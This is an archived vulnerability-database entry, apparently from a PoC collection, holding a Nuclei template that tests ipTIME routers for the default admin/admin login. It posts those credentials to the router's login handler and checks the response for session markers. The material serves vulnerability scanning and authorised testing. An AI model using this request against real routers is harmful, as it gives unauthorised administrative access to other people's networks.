---
title: 'iptime-default-login: ipTIME Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: iptime
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/iptime/iptime-default-login.yaml
biupoc_url: https://poc.biu.life/ti/neuddJhQvsi-r-q4KTLH65kiATqMrIe3uKLiwbJi-2natjI4HwuGUrnEdp8ejWdVkA0i4HR9lkVJv2c
references:
- https://router-network.com/iptime-router-login
- https://modemly.com/login-to-ipTIME
- https://portforward.com/iptime/passwords/
- https://www.192-168-1-1-ip.co/iptime/routers/870/
- https://router-network.com/iptime/n904
- https://www.hardreset.info/devices/iptime/iptime-a2004ns/faq/default-password/default-password/
- https://en.ipshu.com/router-brand/ipTIME
- http://koreatechblog.com/iptime-reset/
- https://www.unggulcenter.org/iptime-default-password-user-name-router/
- https://m.blog.naver.com/meyouhappy/221576825822
---

# iptime-default-login: ipTIME Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/neuddJhQvsi-r-q4KTLH65kiATqMrIe3uKLiwbJi-2natjI4HwuGUrnEdp8ejWdVkA0i4HR9lkVJv2c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：iptime
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ipTIME default admin credentials were discovered.

## PoC

```yaml
id: iptime-default-login

info:
  name: ipTIME Default Login
  author: gy741
  severity: high
  description: ipTIME default admin credentials were discovered.
  reference:
    - https://www.freewebtools.com/IPTIME/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: iptime,default-login,vuln

http:
  - raw:
      - |
        POST /sess-bin/login_handler.cgi HTTP/1.1
        Host: {{Hostname}}
        Referer: {{BaseURL}}/sess-bin/login_session.cgi

        username={{username}}&passwd={{password}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "setCookie"
          - "efm_session_id"
          - "login.cgi"
        part: body
        condition: and
# digest: 4a0a0047304502201927c4e9a728a93d3cabd296886588c2de77067b6176b05d58a4f09a93e16f8c022100c3a402daf8ec17e52207b197a51157bbaa2f44c18f58557f3634f48414b0a051:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_iptime-default-login-iptime-default-login.yaml`](../../pocs/2025/2025_iptime-default-login-iptime-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/iptime/iptime-default-login.yaml
- https://router-network.com/iptime-router-login
- https://modemly.com/login-to-ipTIME
- https://portforward.com/iptime/passwords/
- https://www.192-168-1-1-ip.co/iptime/routers/870/
- https://router-network.com/iptime/n904
- https://www.hardreset.info/devices/iptime/iptime-a2004ns/faq/default-password/default-password/
- https://en.ipshu.com/router-brand/ipTIME
- http://koreatechblog.com/iptime-reset/
- https://www.unggulcenter.org/iptime-default-password-user-name-router/
- https://m.blog.naver.com/meyouhappy/221576825822
